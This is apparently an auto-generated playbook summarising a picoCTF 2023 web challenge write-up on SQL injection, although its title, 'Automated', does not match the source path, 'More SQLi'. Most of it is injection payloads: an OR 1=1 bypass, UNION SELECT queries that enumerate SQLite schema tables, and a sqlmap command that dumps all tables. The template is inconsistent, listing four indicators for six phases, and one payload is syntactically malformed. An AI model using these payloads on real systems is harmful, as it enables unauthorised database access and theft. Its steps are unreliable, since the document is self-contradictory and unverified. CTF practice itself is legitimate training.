# Automated

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89D5D83C0AD267BD`
> Repository: Adamkadaban/CTFs
> Original path: 1.CTFs/PicoCTF 2023/web/More SQLi/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/PicoCTF%202023/web/More%20SQLi/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

Public picoctf write-up for Automated.

## Concept

Reproduce the documented solution for Automated and recover the flag.

## Objective

Reproduce the documented solution for Automated and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

burpsuite, sqlmap

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
' OR 1=1--

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
sqlmap -r search.req --dbms=sqlite --dump-all
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Algiers' UNION ALL SELECT sqlite_version(),NULL,NULL --

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
' UNION ALL SELECT sql FROM sqlite_schema,NULL,NULL --

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
' UNION ALL SELECT tbl_name,NULL,NULL FROM sqlite_master--

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
' UNION ALL SELECT sql,NULL,NULL FROM sqlite_master--

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `1.CTFs/PicoCTF 2023/web/More SQLi/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/1.CTFs/PicoCTF%202023/web/More%20SQLi/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
